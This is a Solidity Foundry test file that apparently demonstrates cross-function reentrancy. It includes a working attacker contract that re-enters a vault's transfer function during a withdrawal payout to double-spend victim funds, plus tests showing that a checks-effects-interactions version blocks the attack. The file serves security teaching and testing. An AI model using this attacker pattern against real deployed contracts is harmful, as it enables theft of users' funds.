// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {CrossFunctionVulnerable, CrossFunctionSafer} from "../src/CrossFunctionReentrancy.sol";

interface ICreditVault {
    function deposit() external payable;
    function transfer(address to, uint256 amount) external;
    function withdraw() external;
    function credit(address account) external view returns (uint256);
}

/// @dev During its withdrawal payout, re-enters through `transfer` to move its
///      not-yet-cleared credit to an accomplice.
contract CrossFunctionAttacker {
    ICreditVault public immutable target;
    address public immutable accomplice;
    bool public transferBlocked;
    bool private entered;

    constructor(ICreditVault target_, address accomplice_) {
        target = target_;
        accomplice = accomplice_;
    }

    function attack() external payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (entered) return;
        entered = true;

        uint256 stale = target.credit(address(this));
        (bool ok,) = address(target).call(abi.encodeCall(ICreditVault.transfer, (accomplice, msg.value)));
        // Against the safer vault the credit is already zero, so `stale` is 0
        // and the transfer fails.
        if (!ok || stale == 0) transferBlocked = true;
    }
}

contract CrossFunctionReentrancyTest is Test {
    address internal accomplice = makeAddr("accomplice");

    function setUp() public {
        vm.deal(address(this), 100 ether);
    }

    function testLockOnWithdrawOnlyStillAllowsDoubleSpend() public {
        CrossFunctionVulnerable target = new CrossFunctionVulnerable();
        target.deposit{value: 5 ether}(); // Victim funds.

        CrossFunctionAttacker attacker = new CrossFunctionAttacker(ICreditVault(address(target)), accomplice);
        attacker.attack{value: 1 ether}();

        // The attacker was paid 1 ETH, and its 1 ETH credit also moved to the
        // accomplice during the payout.
        assertEq(address(attacker).balance, 1 ether, "attacker payout");
        assertEq(target.credit(accomplice), 1 ether, "credit copied to accomplice");

        vm.prank(accomplice);
        target.withdraw();

        // One 1 ETH deposit was withdrawn twice; the extra 1 ETH came from the victim.
        assertEq(address(attacker).balance + accomplice.balance, 2 ether, "double spend");
        assertEq(address(target).balance, 4 ether, "victim lost 1 ETH");
        assertFalse(attacker.transferBlocked());
    }

    function testChecksEffectsInteractionsBlocksCrossFunctionReentrancy() public {
        CrossFunctionSafer target = new CrossFunctionSafer();
        target.deposit{value: 5 ether}();

        CrossFunctionAttacker attacker = new CrossFunctionAttacker(ICreditVault(address(target)), accomplice);
        attacker.attack{value: 1 ether}();

        assertTrue(attacker.transferBlocked(), "transfer during payout should fail");
        assertEq(address(attacker).balance, 1 ether, "attacker gets only its own deposit");
        assertEq(target.credit(accomplice), 0, "nothing moved to accomplice");
        assertEq(address(target).balance, 5 ether, "victim funds intact");

        vm.prank(accomplice);
        vm.expectRevert(CrossFunctionSafer.NothingToWithdraw.selector);
        target.withdraw();
    }

    function testSaferTransferMovesCredit() public {
        CrossFunctionSafer target = new CrossFunctionSafer();
        target.deposit{value: 3 ether}();

        target.transfer(accomplice, 1 ether);

        assertEq(target.credit(address(this)), 2 ether);
        assertEq(target.credit(accomplice), 1 ether);
    }

    function testSaferTransferRejectsInsufficientCredit() public {
        CrossFunctionSafer target = new CrossFunctionSafer();
        target.deposit{value: 1 ether}();

        vm.expectRevert(CrossFunctionSafer.InsufficientCredit.selector);
        target.transfer(accomplice, 2 ether);
    }
}
